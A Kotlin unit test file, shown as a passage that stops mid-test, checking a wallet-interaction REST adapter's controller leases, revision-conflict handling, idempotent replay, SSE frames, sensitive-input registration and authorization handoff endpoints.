/*
 * Copyright 2026 Sphereon International B.V.
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 */

package com.sphereon.wallet.interaction.client.rest

import com.sphereon.core.api.binary.typeToken
import com.sphereon.core.api.service.TypedServiceCommandAdapter
import com.sphereon.wallet.interaction.*
import kotlinx.coroutines.CancellationException
import kotlin.test.assertSame
import kotlin.test.assertFailsWith
import com.sphereon.core.api.IdkResult
import com.sphereon.core.api.Err
import com.sphereon.core.api.Ok
import com.sphereon.core.api.conf.AppConfigService
import com.sphereon.core.api.conf.ConfigLevel
import com.sphereon.core.api.conf.ConfigService
import com.sphereon.core.api.conf.PrincipalConfigService
import com.sphereon.core.api.conf.TenantConfigService
import com.sphereon.core.api.context.ContextConfig
import com.sphereon.core.api.context.IdkScope
import com.sphereon.core.api.context.SessionExecution
import com.sphereon.core.api.error.IdkError
import com.sphereon.core.api.error.IdkErrorType
import com.sphereon.core.api.http.GenericHttpRequest
import com.sphereon.core.api.http.GenericHttpResponse
import com.sphereon.core.api.http.command.HttpEndpointCommand
import com.sphereon.core.api.http.command.HttpEndpointCommandRegistry
import com.sphereon.core.api.http.dispatch.HttpAdapterRouteMatch
import com.sphereon.core.api.log.AsyncLogService
import com.sphereon.core.api.log.LogMessage
import com.sphereon.core.api.log.LogService
import com.sphereon.core.api.log.LoggerConfig
import com.sphereon.core.api.log.SessionLogManager
import com.sphereon.core.api.log.SessionLogService
import com.sphereon.di.context.NoOpSessionContext
import com.sphereon.di.session.SessionContext
import com.sphereon.di.session.SessionContextManager
import com.sphereon.wallet.interaction.DispatchWalletInteractionActionBody
import com.sphereon.wallet.interaction.WalletApprovalOperation
import com.sphereon.wallet.interaction.WalletCounterpartyAssociationDecision
import com.sphereon.wallet.interaction.WalletCounterpartyRole
import com.sphereon.wallet.interaction.WalletCounterpartySummary
import com.sphereon.wallet.interaction.WalletCounterpartyTrustSummary
import com.sphereon.wallet.interaction.ConsumeWalletInteractionHandoffRequest
import com.sphereon.wallet.interaction.ConsumeWalletInteractionHandoffResult
import com.sphereon.wallet.interaction.RegisterWalletInteractionSensitiveInputRequest
import com.sphereon.wallet.interaction.RegisterWalletInteractionSensitiveInputResult
import com.sphereon.wallet.interaction.StartWalletInteractionBody
import com.sphereon.wallet.interaction.WalletEntryPoint
import com.sphereon.wallet.interaction.WalletInteractionCompletionTransport
import com.sphereon.wallet.interaction.WalletInteractionAction
import com.sphereon.wallet.interaction.WalletInteractionApiConstants
import com.sphereon.wallet.interaction.WalletInteractionClientFrame
import com.sphereon.wallet.interaction.WalletInteractionClientFrameType
import com.sphereon.wallet.interaction.WalletInteractionContext
import com.sphereon.wallet.interaction.WalletInteractionInput
import com.sphereon.wallet.interaction.WalletInteractionLaunchAuthority
import com.sphereon.wallet.interaction.WalletInteractionRevisionConflict
import com.sphereon.wallet.interaction.WalletInteractionServerFrame
import com.sphereon.wallet.interaction.WalletInteractionServerFrameType
import com.sphereon.wallet.interaction.WalletInteractionSession
import com.sphereon.wallet.interaction.WalletInteractionSessionEnvelope
import com.sphereon.wallet.interaction.WalletInteractionSessionId
import com.sphereon.wallet.interaction.WalletInteractionState
import com.sphereon.wallet.interaction.WalletInteractionPrivateSessionData
import com.sphereon.wallet.interaction.WalletInteractionProtocolAdapter
import com.sphereon.wallet.interaction.WalletInteractionStateEnvelope
import com.sphereon.wallet.interaction.WalletInteractionSensitiveInputPurpose
import com.sphereon.wallet.interaction.WalletInteractionStateEvent
import com.sphereon.wallet.interaction.WalletInteractionStatus
import com.sphereon.wallet.interaction.WalletSecurityAssurance
import com.sphereon.wallet.interaction.WalletSecurityChallenge
import com.sphereon.wallet.interaction.WalletSecurityChallengeKind
import com.sphereon.wallet.interaction.WalletTrustSource
import com.sphereon.wallet.interaction.WalletTrustSourceType
import com.sphereon.wallet.interaction.WalletTrustStatus
import com.sphereon.wallet.interaction.actionsPath
import com.sphereon.wallet.interaction.eventsPath
import com.sphereon.wallet.interaction.framePath
import com.sphereon.wallet.interaction.impl.CancelWalletInteractionCommandImpl
import com.sphereon.wallet.interaction.impl.ConsumeWalletInteractionAuthorizationHandoffCommandImpl
import com.sphereon.wallet.interaction.impl.ConsumeWalletInteractionCompletionHandoffCommandImpl
import com.sphereon.wallet.interaction.impl.DefaultWalletInteractionEngine
import com.sphereon.wallet.interaction.impl.FixedWalletInteractionSessionIdGenerator
import com.sphereon.wallet.interaction.impl.GetWalletInteractionEventsCommandImpl
import com.sphereon.wallet.interaction.impl.GetWalletInteractionStateCommandImpl
import com.sphereon.wallet.interaction.impl.InMemoryWalletInteractionPrivateSessionStore
import com.sphereon.wallet.interaction.impl.InMemoryWalletInteractionSessionStore
import com.sphereon.wallet.interaction.impl.RegisterWalletInteractionSensitiveInputCommandImpl
import com.sphereon.wallet.interaction.impl.StoreBackedWalletInteractionSensitiveInputAuthority
import com.sphereon.wallet.interaction.impl.ResumeWalletInteractionCommandImpl
import com.sphereon.wallet.interaction.impl.StartWalletInteractionCommandImpl
import com.sphereon.wallet.interaction.impl.StaticWalletInteractionProtocolAdapter
import com.sphereon.wallet.interaction.impl.SubmitWalletInteractionActionCommandImpl
import com.sphereon.wallet.interaction.interactionPath
import com.sphereon.wallet.interaction.interactionsPath
import com.sphereon.wallet.interaction.authorizationHandoffPath
import com.sphereon.wallet.interaction.sensitiveInputsPath
import com.sphereon.wallet.interaction.statePath
import kotlinx.coroutines.test.runTest
import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertNotNull
import kotlin.test.assertNull
import kotlin.test.assertTrue
import com.sphereon.wallet.interaction.WalletInteractionDiagnostics

class WalletInteractionHttpAdapterTest {

    @Test
    fun controllerDescriptorsRetainNativeAuthorizationIdentities() {
        val description = WalletInteractionHttpAdapterDescriptorProvider().describe()
        val endpoints = listOf(
            Triple(WalletInteractionApiConstants.EndpointCommands.GET_CONTROLLER, WalletInteractionApiConstants.Commands.GET_CONTROLLER, "getWalletInteractionController"),
            Triple(WalletInteractionApiConstants.EndpointCommands.ACQUIRE_CONTROLLER, WalletInteractionApiConstants.Commands.ACQUIRE_CONTROLLER, "acquireWalletInteractionController"),
            Triple(WalletInteractionApiConstants.EndpointCommands.RENEW_CONTROLLER, WalletInteractionApiConstants.Commands.RENEW_CONTROLLER, "renewWalletInteractionController"),
        )
        endpoints.forEach { (handlerId, nativeId, operationId) ->
            val endpoint = description.endpoints.single { it.handlerCommandId == handlerId }
            assertEquals(nativeId, endpoint.commandId)
            assertEquals(operationId, endpoint.operationId)
            assertTrue(endpoint.pathPattern.startsWith(WalletInteractionApiConstants.BASE_PATH))
        }
    }

    @Test
    fun controllerEndpointsForwardPathBindingsAndNativeLeaseResults() = runTest {
        val lease = WalletInteractionControllerLease("lease", "path-wallet", WalletInteractionSessionId("path-session"), "app", 10, 100, 7, 2)
        val acquired = WalletInteractionControllerLeaseResult(WalletInteractionControllerTransition.ACQUIRED, lease)
        var getInput: GetWalletInteractionControllerArgs? = null
        var acquireInput: AcquireWalletInteractionControllerArgs? = null
        var renewInput: RenewWalletInteractionControllerArgs? = null
        val get = RecordingGetController { getInput = it; Ok(GetWalletInteractionControllerResult(lease)) }
        val acquire = RecordingAcquireController { acquireInput = it; Ok(acquired) }
        val renew = RecordingRenewController { renewInput = it; Ok(acquired.copy(transition = WalletInteractionControllerTransition.RENEWED)) }
        val got = GetWalletInteractionControllerHttpEndpointCommandImpl(TestSessionExecution, get).execute(controllerRequest("", WalletInteractionApiConstants.Paths.CONTROLLER, "GET"))
        assertTrue(got is Ok)
        assertEquals(GetWalletInteractionControllerArgs("path-wallet", WalletInteractionSessionId("path-session")), getInput)
        assertEquals(lease, defaultWalletInteractionJson.decodeFromString(GetWalletInteractionControllerResult.serializer(), requireBody(got.value.body)).lease)
        val acquiredResponse = AcquireWalletInteractionControllerHttpEndpointCommandImpl(TestSessionExecution, acquire).execute(controllerRequest("""{"appRegistrationId":"app","expectedProcessRevision":7,"idempotencyKey":"acquire"}"""))
        assertTrue(acquiredResponse is Ok)
        assertEquals(AcquireWalletInteractionControllerArgs("path-wallet", WalletInteractionSessionId("path-session"), "app", 7, "acquire"), acquireInput)
        assertEquals(acquired, defaultWalletInteractionJson.decodeFromString(WalletInteractionControllerLeaseResult.serializer(), requireBody(acquiredResponse.value.body)))
        val renewed = RenewWalletInteractionControllerHttpEndpointCommandImpl(TestSessionExecution, renew).execute(controllerRequest("""{"appRegistrationId":"app","controllerLeaseId":"lease","expectedLeaseRevision":2,"idempotencyKey":"renew"}""", WalletInteractionApiConstants.Paths.RENEW_CONTROLLER))
        assertTrue(renewed is Ok)
        assertEquals(RenewWalletInteractionControllerArgs("path-wallet", WalletInteractionSessionId("path-session"), "app", "lease", 2, "renew"), renewInput)
    }

    @Test
    fun controllerEndpointsPreserveNativeAuthorityRefusalsAndCancellation() = runTest {
        val refusal = IdkError.ILLEGAL_ARGUMENT_ERROR(message = "native_controller_owner_refused")
        val acquire = AcquireWalletInteractionControllerHttpEndpointCommandImpl(TestSessionExecution, RecordingAcquireController { Err(refusal) })
        val body = """{"appRegistrationId":"app","expectedProcessRevision":7,"idempotencyKey":"acquire"}"""
        val result = acquire.execute(controllerRequest(body))
        assertTrue(result is Err)
        assertSame(refusal, result.error)
        val cancelled = CancellationException("cancelled")
        val renew = RenewWalletInteractionControllerHttpEndpointCommandImpl(TestSessionExecution, RecordingRenewController { throw cancelled })
        val propagated = assertFailsWith<CancellationException> {
            renew.execute(controllerRequest("""{"appRegistrationId":"app","controllerLeaseId":"lease","expectedLeaseRevision":2,"idempotencyKey":"renew"}""", WalletInteractionApiConstants.Paths.RENEW_CONTROLLER))
        }
        assertEquals(cancelled.message, propagated.message)
        assertTrue(generateSequence<Throwable>(propagated) { it.cause }.any { it === cancelled })
    }

    @Test
    fun controllerInvalidInputsDoNotReachNativeAuthority() = runTest {
        var calls = 0
        val acquire = AcquireWalletInteractionControllerHttpEndpointCommandImpl(TestSessionExecution, RecordingAcquireController { calls++; error("must not dispatch") })
        for (body in listOf(
            """{"appRegistrationId":" ","expectedProcessRevision":0,"idempotencyKey":"x"}""",
            """{"appRegistrationId":"app","expectedProcessRevision":-1,"idempotencyKey":"x"}""",
            """{"appRegistrationId":"app","expectedProcessRevision":0,"idempotencyKey":" "}""",
        )) {
            val request = controllerRequest(body)
            assertTrue(acquire.supports(request))
            assertTrue(acquire.execute(request) is Err)
        }
        val renew = RenewWalletInteractionControllerHttpEndpointCommandImpl(TestSessionExecution, RecordingRenewController { calls++; error("must not dispatch") })
        for (body in listOf(
            """{"appRegistrationId":"app","controllerLeaseId":" ","expectedLeaseRevision":1,"idempotencyKey":"x"}""",
            """{"appRegistrationId":"app","controllerLeaseId":"lease","expectedLeaseRevision":0,"idempotencyKey":"x"}""",
        )) {
            val request = controllerRequest(body, WalletInteractionApiConstants.Paths.RENEW_CONTROLLER)
            assertTrue(renew.supports(request))
            assertTrue(renew.execute(request) is Err)
        }
        assertEquals(0, calls)
    }

    @Test
    fun dispatchForwardsControllerAuthorityWithoutSynthesizingBindings() = runTest {
        var captured: SubmitWalletInteractionActionArgs? = null
        val state = WalletInteractionState.resolving(WalletInteractionSessionId("path-session"), WalletInteractionInput("path-wallet", WalletEntryPoint.rawQr("qr")))
        val command = object : TypedServiceCommandAdapter<SubmitWalletInteractionActionArgs, WalletInteractionState, IdkError>(
            commandId = SubmitWalletInteractionActionCommand.COMMAND_ID, execution = TestSessionExecution,
            inputTypeToken = typeToken<SubmitWalletInteractionActionArgs>(), outputTypeToken = typeToken<WalletInteractionState>(),
        ), SubmitWalletInteractionActionCommand {
            override val commandId: String get() = SubmitWalletInteractionActionCommand.COMMAND_ID
            override suspend fun doExecute(args: SubmitWalletInteractionActionArgs, applyDuring: (SubmitWalletInteractionActionArgs) -> SubmitWalletInteractionActionArgs): IdkResult<WalletInteractionState, IdkError> {
                captured = applyDuring(args)
                return Ok(state)
            }
        }
        val endpoint = DispatchWalletInteractionActionHttpEndpointCommandImpl(TestSessionExecution, command, GetWalletInteractionStateCommandImpl(TestSessionExecution, testEngine()))
        for ((app, lease) in listOf("app" to "lease", null to null)) {
            val body = DispatchWalletInteractionActionBody(WalletInteractionAction.continueFlow(), idempotencyKey = "attempt", appRegistrationId = app, controllerLeaseId = lease)
            assertTrue(endpoint.execute(controllerRequest(defaultWalletInteractionJson.encodeToString(DispatchWalletInteractionActionBody.serializer(), body), WalletInteractionApiConstants.Paths.ACTIONS)) is Ok)
            assertEquals(app, captured?.appRegistrationId)
            assertEquals(lease, captured?.controllerLeaseId)
            assertEquals("path-wallet", captured?.walletUnitId)
            assertEquals(WalletInteractionSessionId("path-session"), captured?.sessionId)
        }
    }

    @Test
    fun controllerReadWithoutLeaseRoundTripsNativeEmptyObject() = runTest {
        val endpoint = GetWalletInteractionControllerHttpEndpointCommandImpl(TestSessionExecution,
            RecordingGetController { Ok(GetWalletInteractionControllerResult(null)) })
        val result = endpoint.execute(controllerRequest("", WalletInteractionApiConstants.Paths.CONTROLLER, "GET"))
        assertTrue(result is Ok)
        assertEquals(200, result.value.statusCode)
        assertEquals("{}", result.value.body)
        assertNull(defaultWalletInteractionJson.decodeFromString(GetWalletInteractionControllerResult.serializer(), requireBody(result.value.body)).lease)
    }

    private fun controllerRequest(
        body: String,
        path: String = WalletInteractionApiConstants.Paths.ACQUIRE_CONTROLLER,
        method: String = "POST",
    ): GenericHttpRequest = GenericHttpRequest.withTextBody(
        method = method,
        path = path.replace("{walletUnitId}", "path-wallet").replace("{sessionId}", "path-session"),
        pathParameters = mapOf("walletUnitId" to "path-wallet", "sessionId" to "path-session"), body = body,
    )

    @Test
    fun descriptorProviderPublishesFullPathsAndMatchingAdapterId() {
        val description = WalletInteractionHttpAdapterDescriptorProvider().describe()

        assertEquals(WalletInteractionHttpAdapter.ADAPTER_ID, description.id)
        assertEquals(WalletInteractionApiConstants.BASE_PATH, description.mount.adapterBasePath)
        assertEquals(
            WalletInteractionApiConstants.Paths.INTERACTIONS,
            StartWalletInteractionHttpEndpointCommand.ENDPOINT.pathPattern,
        )
        assertTrue(
            description.endpoints.any {
                it.pathPattern == "${WalletInteractionApiConstants.BASE_PATH}${WalletInteractionApiConstants.Paths.EVENTS}"
            },
        )
        assertTrue(
            description.endpoints.any {
                it.pathPattern == "${WalletInteractionApiConstants.BASE_PATH}${WalletInteractionApiConstants.Paths.SENSITIVE_INPUTS}"
            },
        )
        // Interaction history is served by the wallet history API, not by an activity endpoint here.
        assertTrue(description.endpoints.none { it.pathPattern.endsWith("/activity") })
        val completionEndpoint = description.endpoints.single {
            it.handlerCommandId == WalletInteractionApiConstants.EndpointCommands.CONSUME_COMPLETION_HANDOFF
        }
        assertEquals(WalletInteractionApiConstants.Commands.CONSUME_COMPLETION_HANDOFF, completionEndpoint.commandId)
        assertEquals(WalletInteractionApiConstants.EndpointCommands.CONSUME_COMPLETION_HANDOFF, completionEndpoint.handlerCommandId)
        val frameEndpoint =
            description.endpoints.single { it.handlerCommandId == WalletInteractionApiConstants.EndpointCommands.FRAME }
        assertEquals(WalletInteractionApiConstants.Commands.FRAME, frameEndpoint.commandId)
        // commandId is the neutral service command the endpoint authorizes as, and it must equal
        // the x-command-id of the wallet-interaction contract. handlerCommandId is the separate
        // route-dispatch key. Asserting both keeps a policy written against the published command
        // id from silently missing these two endpoints.
        val sensitiveInputEndpoint =
            description.endpoints.single { it.handlerCommandId == WalletInteractionApiConstants.EndpointCommands.REGISTER_SENSITIVE_INPUT }
        assertEquals("wallet.interaction.register-sensitive-input", sensitiveInputEndpoint.commandId)
        val consumeHandoffEndpoint =
            description.endpoints.single { it.handlerCommandId == WalletInteractionApiConstants.EndpointCommands.CONSUME_AUTHORIZATION_HANDOFF }
        assertEquals("wallet.interaction.consume-authorization-handoff", consumeHandoffEndpoint.commandId)
        assertTrue(
            description.endpoints.any {
                it.pathPattern == "${WalletInteractionApiConstants.BASE_PATH}${WalletInteractionApiConstants.Paths.AUTHORIZATION_HANDOFF}"
            },
        )
    }

    @Test
    fun commandBackedAdapterRoutesRestLifecycleToInteractionClient() =
        runTest {
            val engine = testEngine()
            val adapter = testAdapter(engine)
            val input = WalletInteractionInput("wallet", WalletEntryPoint.rawQr("openid-credential-offer://?credential_offer=x"))

            val startedResponse =
                adapter.handle(
                    GenericHttpRequest.withTextBody(
                        method = "POST",
                        path = WalletInteractionApiConstants.interactionsPath("wallet"),
                        body =
                            defaultWalletInteractionJson.encodeToString(
                                StartWalletInteractionBody.serializer(),
                                StartWalletInteractionBody(input),
                            ),
                    ),
                )
            val started =
                defaultWalletInteractionJson
                    .decodeFromString(WalletInteractionSessionEnvelope.serializer(), requireBody(startedResponse.body))
                    .session

            assertEquals(201, startedResponse.statusCode)
            assertEquals(WalletInteractionStatus.CounterpartyNotice, started.state.status)

            val stateResponse =
                adapter.handle(
                    GenericHttpRequest(
                        method = "GET",
                        path = WalletInteractionApiConstants.statePath("wallet", started.sessionId),
                    ),
                )
            val state =
                defaultWalletInteractionJson
                    .decodeFromString(WalletInteractionStateEnvelope.serializer(), requireBody(stateResponse.body))
                    .state

            assertEquals(started.state, state)

            val actionResponse =
                adapter.handle(
                    GenericHttpRequest.withTextBody(
                        method = "POST",
                        path = WalletInteractionApiConstants.actionsPath("wallet", started.sessionId),
                        body =
                            defaultWalletInteractionJson.encodeToString(
                                DispatchWalletInteractionActionBody.serializer(),
                                DispatchWalletInteractionActionBody(WalletInteractionAction.continueFlow()),
                            ),
                    ),
                )
            val afterAction =
                defaultWalletInteractionJson
                    .decodeFromString(WalletInteractionStateEnvelope.serializer(), requireBody(actionResponse.body))
                    .state

            assertEquals(WalletInteractionStatus.Completed, afterAction.status)

            val cancelResponse =
                adapter.handle(
                    GenericHttpRequest(
                        method = "DELETE",
                        path = WalletInteractionApiConstants.interactionPath("wallet", started.sessionId),
                    ),
                )

            assertEquals(200, cancelResponse.statusCode)
            assertEquals(WalletInteractionStatus.Cancelled, engine.observe(started.sessionId).value.status)
        }

    @Test
    fun currentOpenApiStateFieldsRoundTripThroughTheRestStateEndpoint() = runTest {
        val baseAdapter = StaticWalletInteractionProtocolAdapter.oid4vci()
        val operations = listOf(WalletApprovalOperation("holder-signing-key", "sha256:approved-input"))
        val trustSources = listOf(
            WalletTrustSource(
                type = WalletTrustSourceType.TRUST_DOMAIN,
                identifier = "trust-domain:example",
                displayName = "Example trust domain",
            ),
            WalletTrustSource(
                type = WalletTrustSourceType.WALLET_TRUST_ANCHOR,
                identifier = "wallet-anchor:example",
                displayName = "Example wallet anchor",
            ),
        )
        val adapterWithCurrentContractFields = object : WalletInteractionProtocolAdapter by baseAdapter {
            override suspend fun start(
                context: WalletInteractionContext,
                entryPoint: WalletEntryPoint,
            ) = baseAdapter.start(context, entryPoint).let { session ->
                session.copy(
                    state = session.state.copy(
                        completionHandoffTransport = WalletInteractionCompletionTransport.DIGITAL_CREDENTIALS_API,
                        securityChallenge = WalletSecurityChallenge(
                            challengeId = "challenge-current-schema",
                            kind = WalletSecurityChallengeKind.PASSKEY,
                            reasonKey = "wallet.interaction.approval.required",
                            requiredAssurance = WalletSecurityAssurance.PASSKEY,
                            operations = operations,
                        ),
                        trust = WalletCounterpartyTrustSummary(
                            counterparty = WalletCounterpartySummary(
                                role = WalletCounterpartyRole.ISSUER,
                                identifier = "https://issuer.example",
                            ),
                            status = WalletTrustStatus.TRUSTED,
                            sources = trustSources,
                        ),
                    ),
                )
            }
        }
        val adapter = testAdapter(testEngine(adapters = listOf(adapterWithCurrentContractFields)))

        val startedResponse = adapter.handle(
            GenericHttpRequest.withTextBody(
                method = "POST",
                path = WalletInteractionApiConstants.interactionsPath("wallet"),
                body = defaultWalletInteractionJson.encodeToString(
                    StartWalletInteractionBody.serializer(),
                    StartWalletInteractionBody(
                        WalletInteractionInput("wallet", WalletEntryPoint.rawQr("openid-credential-offer://?credential_offer=x")),
                    ),
                ),
            ),
        )
        val started = defaultWalletInteractionJson.decodeFromString(
            WalletInteractionSessionEnvelope.serializer(),
            requireBody(startedResponse.body),
        ).session
        val stateResponse = adapter.handle(
            GenericHttpRequest(
                method = "GET",
                path = WalletInteractionApiConstants.statePath("wallet", started.sessionId),
            ),
        )
        val state = defaultWalletInteractionJson.decodeFromString(
            WalletInteractionStateEnvelope.serializer(),
            requireBody(stateResponse.body),
        ).state

        assertEquals(started.state, state)
        assertEquals(WalletInteractionCompletionTransport.DIGITAL_CREDENTIALS_API, state.completionHandoffTransport)
        assertEquals(operations, state.securityChallenge?.operations)
        assertEquals(
            listOf(WalletTrustSourceType.TRUST_DOMAIN, WalletTrustSourceType.WALLET_TRUST_ANCHOR),
            state.trust?.sources?.map { it.type },
        )
        assertEquals(trustSources, state.trust?.sources)
    }

    @Test
    fun sseEndpointReturnsBoundedSnapshotFrame() =
        runTest {
            val adapter = testAdapter(testEngine())
            val session = start(adapter)

            val response =
                adapter.handle(
                    GenericHttpRequest(
                        method = "GET",
                        path = WalletInteractionApiConstants.eventsPath("wallet", session.sessionId),
                    ),
                )

            assertEquals(200, response.statusCode)
            assertEquals("text/event-stream", response.headers["Content-Type"])
            assertTrue(requireBody(response.body).contains("event: ${WalletInteractionApiConstants.Sse.EVENT_STATE}"))
            assertTrue(requireBody(response.body).contains("\"revision\":${session.state.revision}"))

            val alreadySeen =
                adapter.handle(
                    GenericHttpRequest(
                        method = "GET",
                        path = WalletInteractionApiConstants.eventsPath("wallet", session.sessionId),
                        headers = mapOf(WalletInteractionApiConstants.Sse.LAST_EVENT_ID_HEADER to session.state.revision.toString()),
                    ),
                )

            assertEquals(200, alreadySeen.statusCode)
            assertEquals("", alreadySeen.body)
        }

    @Test
    fun frameEndpointRoutesClientFrame() =
        runTest {
            val adapter = testAdapter(testEngine())
            val session = start(adapter)

            val response =
                adapter.handle(
                    GenericHttpRequest.withTextBody(
                        method = "POST",
                        path = WalletInteractionApiConstants.framePath("wallet", session.sessionId),
                        body =
                            defaultWalletInteractionJson.encodeToString(
                                WalletInteractionClientFrame.serializer(),
                                WalletInteractionClientFrame(
                                    type = WalletInteractionClientFrameType.DISPATCH_ACTION,
                                    sessionId = session.sessionId,
                                    action = WalletInteractionAction.continueFlow(),
                                    lastRevision = session.state.revision,
                                ),
                            ),
                    ),
                )
            val frame =
                defaultWalletInteractionJson.decodeFromString(
                    WalletInteractionServerFrame.serializer(),
                    requireBody(response.body),
                )

            assertEquals(200, response.statusCode)
            assertEquals(WalletInteractionServerFrameType.STATE, frame.type)
            assertEquals(WalletInteractionStatus.Completed, frame.state?.status)
        }

    @Test
    fun actionsEndpointAppliesDispatchThatNamesTheCurrentRevision() =
        runTest {
            val adapter = testAdapter(testEngine())
            val session = start(adapter)

            val response = dispatch(adapter, session.sessionId, expectedRevision = session.state.revision)

            assertEquals(200, response.statusCode)
            val state =
                defaultWalletInteractionJson
                    .decodeFromString(WalletInteractionStateEnvelope.serializer(), requireBody(response.body))
                    .state
            assertEquals(WalletInteractionStatus.Completed, state.status)
        }

    /**
     * The stale-render case: the operator approves against a revision the session has already
     * moved past. The dispatch must be refused rather than applied, and the refusal must carry
     * enough for the client to re-render.
     */
    @Test
    fun actionsEndpointRefusesDispatchAgainstStaleRevision() =
        runTest {
            val engine = testEngine()
            val adapter = testAdapter(engine)
            val session = start(adapter)
            val staleRevision = session.state.revision
            // Advance the session so the revision the client is holding is no longer current.
            dispatch(adapter, session.sessionId, expectedRevision = null)
            val currentRevision = engine.observe(session.sessionId).value.revision
            assertTrue(currentRevision != staleRevision)

            val response = dispatch(adapter, session.sessionId, expectedRevision = staleRevision)

            assertEquals(409, response.statusCode)
            val conflict =
                defaultWalletInteractionJson
                    .decodeFromString(WalletInteractionRevisionConflict.serializer(), requireBody(response.body))
            assertEquals(session.sessionId, conflict.sessionId)
            assertEquals(staleRevision, conflict.expectedRevision)
            assertEquals(currentRevision, conflict.currentRevision)
            assertEquals(currentRevision, conflict.state.revision)
        }

    @Test
    fun actionsEndpointReplaysMatchingIdempotencyReceiptAfterSessionAdvances() =
        runTest {
            val engine = testEngine()
            val adapter = testAdapter(engine)
            val session = start(adapter)
            val initialRevision = session.state.revision

            val first =
                dispatch(
                    adapter = adapter,
                    sessionId = session.sessionId,
                    expectedRevision = initialRevision,
                    idempotencyKey = "idem-http-replay-1",
                )
            assertEquals(200, first.statusCode)
            val committed =
                defaultWalletInteractionJson
                    .decodeFromString(WalletInteractionStateEnvelope.serializer(), requireBody(first.body))
                    .state
            assertTrue(committed.revision > initialRevision)

            // Retry with the original expectedRevision + idempotencyKey (simulating a lost response):
            val replayed =
                dispatch(
                    adapter = adapter,
                    sessionId = session.sessionId,
                    expectedRevision = initialRevision,
                    idempotencyKey = "idem-http-replay-1",
                )
            assertEquals(200, replayed.statusCode)
            val replayedState =
                defaultWalletInteractionJson
                    .decodeFromString(WalletInteractionStateEnvelope.serializer(), requireBody(replayed.body))
                    .state
            assertEquals(committed, replayedState)

            // Reusing the same idempotencyKey with a different action must fail rather than replay:
            val substitution =
                dispatch(
                    adapter = adapter,
                    sessionId = session.sessionId,
                    expectedRevision = initialRevision,
                    idempotencyKey = "idem-http-replay-1",
                    action = WalletInteractionAction.decline(),
                )
            assertTrue(substitution.statusCode >= 400)
        }

    @Test
    fun frameEndpointRefusesDispatchFrameAgainstStaleRevision() =
        runTest {
            val engine = testEngine()
            val adapter = testAdapter(engine)
            val session = start(adapter)
            val staleRevision = session.state.revision
            dispatch(adapter, session.sessionId, expectedRevision = null)
            val currentRevision = engine.observe(session.sessionId).value.revision

            val response =
                adapter.handle(
                    GenericHttpRequest.withTextBody(
                        method = "POST",
                        path = WalletInteractionApiConstants.framePath("wallet", session.sessionId),
                        body =
                            defaultWalletInteractionJson.encodeToString(
                                WalletInteractionClientFrame.serializer(),
                                WalletInteractionClientFrame(
                                    type = WalletInteractionClientFrameType.DISPATCH_ACTION,
                                    sessionId = session.sessionId,
                                    action = WalletInteractionAction.continueFlow(),
                                    lastRevision = staleRevision,
                                ),
                            ),
                    ),
                )

            assertEquals(409, response.statusCode)
            val frame =
                defaultWalletInteractionJson
                    .decodeFromString(WalletInteractionServerFrame.serializer(), requireBody(response.body))
            assertEquals(WalletInteractionServerFrameType.ERROR, frame.type)
            assertEquals(WalletInteractionApiConstants.Errors.REVISION_CONFLICT, frame.error?.code)
            assertEquals(currentRevision, frame.revision)
            assertEquals(currentRevision, frame.state?.revision)
        }

    @Test
    fun frameEndpointRejectsPathSessionMismatch() =
        runTest {
            val adapter = testAdapter(testEngine())
            val session = start(adapter)
            val otherSessionId = WalletInteractionSessionId("other")

            val response =
                adapter.handle(
                    GenericHttpRequest.withTextBody(
                        method = "POST",
                        path = WalletInteractionApiConstants.framePath("wallet", session.sessionId),
                        body =
                            defaultWalletInteractionJson.encodeToString(
                                WalletInteractionClientFrame.serializer(),
                                WalletInteractionClientFrame(
                                    type = WalletInteractionClientFrameType.PING,
                                    sessionId = otherSessionId,
                                ),
                            ),
                    ),
                )

            assertEquals(400, response.statusCode)
            assertNotNull(response.body)
        }

    @Test
    fun sensitiveInputEndpointReturnsOnlyTheReference() =
        runTest {
            val adapter = testAdapter(testEngine())
            val session = start(adapter)
            val secretValue = "tx-code-secret-493536"

            val response =
                adapter.handle(
                    GenericHttpRequest.withTextBody(
                        method = "POST",
                        path = WalletInteractionApiConstants.sensitiveInputsPath("wallet", session.sessionId),
                        body =
                            defaultWalletInteractionJson.encodeToString(
                                RegisterWalletInteractionSensitiveInputRequest.serializer(),
                                RegisterWalletInteractionSensitiveInputRequest(
                                    purpose = WalletInteractionSensitiveInputPurpose.OID4VCI_TRANSACTION_CODE,
                                    value = secretValue,
                                ),
                            ),
                    ),
                )

            assertEquals(201, response.statusCode)
            assertEquals("application/json", response.headers["Content-Type"])
            val result =
                defaultWalletInteractionJson.decodeFromString(
                    RegisterWalletInteractionSensitiveInputResult.serializer(),
                    requireBody(response.body),
                )
            assertTrue(result.ref.value.isNotBlank())
            assertTrue(!requireBody(response.body).contains(secretValue))
        }

    @Test
    fun sensitiveInputEndpointRejectsServerSidePurpose() =
        runTest {
            val adapter = testAdapter(testEngine())
            val session = start(adapter)

            val response =
                adapter.handle(
                    GenericHttpRequest.withTextBody(
                        method = "POST",
                        path = WalletInteractionApiConstants.sensitiveInputsPath("wallet", session.sessionId),
                        body =
                            defaultWalletInteractionJson.encodeToString(
                                RegisterWalletInteractionSensitiveInputRequest.serializer(),
                                RegisterWalletInteractionSensitiveInputRequest(
                                    purpose = WalletInteractionSensitiveInputPurpose.OID4VCI_AUTHORIZATION_HANDOFF,
                                    value = "server-side-material",
                                ),
                            ),
                    ),
                )

            assertEquals(400, response.statusCode)
            assertTrue(!requireBody(response.body).contains("server-side-material"))
        }

    @Test
    fun consumeAuthorizationHandoffReturnsTheUrlOnce() =
        runTest {
            val privateStore = InMemoryWalletInteractionPrivateSessionStore()
            val authority = StoreBackedWalletInteractionSensitiveInputAuthority(privateStore)
            val engine = testEngine(authority = authority, privateStore = privateStore)
            val session =
                engine.start(
                    WalletInteractionInput("wallet", WalletEntryPoint.rawQr("openid-credential-offer://?credential_offer=x")),
                )
            val authorizationUrl = "https://issuer.example/authorize?request=abc"
            val ref =
                authority.register(
                    session.sessionId,
                    WalletInteractionSensitiveInputPurpose.OID4VCI_AUTHORIZATION_HANDOFF,
                    authorizationUrl,
                )

            val endpoint =
                ConsumeWalletInteractionAuthorizationHandoffHttpEndpointCommandImpl(
                    TestSessionExecution,
                    ConsumeWalletInteractionAuthorizationHandoffCommandImpl(TestSessionExecution, engine, authority),
                )
            val request =
                GenericHttpRequest.withTextBody(
                    method = "POST",
                    path =
                        WalletInteractionApiConstants.Paths.AUTHORIZATION_HANDOFF
